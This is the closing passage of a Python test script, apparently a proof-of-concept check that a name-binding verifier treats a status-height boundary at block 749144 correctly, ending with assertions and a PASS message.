    ch_d5_b2_gt = copy.deepcopy(ch_d5_b2_eq)
    ch_d5_b2_gt["names"]["id/a2"]["first_error_height"] = 749145  # == h_promo + 1
    st_d5_b2_gt, err_d5_b2_gt = v.verify_origin_and_status(ob_d, to_cv(ch_d5_b2_gt), at_height=749144)
    print(
        f"(d#5b) B_2 h_promo=749144 (at_height=749144): eq_749144=({err_d5_b2_eq}, {st_d5_b2_eq['binding']['name'] if st_d5_b2_eq else None}) | "
        f"gt_749145=({err_d5_b2_gt}, {st_d5_b2_gt['binding']['name'] if st_d5_b2_gt else None})"
    )
    assert st_d5_b2_eq is None and err_d5_b2_eq == "ORIGIN_STATUS_INCOMPLETE"
    assert err_d5_b2_gt is None and st_d5_b2_gt["binding"]["name"] == "id/a2"

    print("PASS: poc_19_rebind_sameblock_and_namestr")


if __name__ == "__main__":
    main()
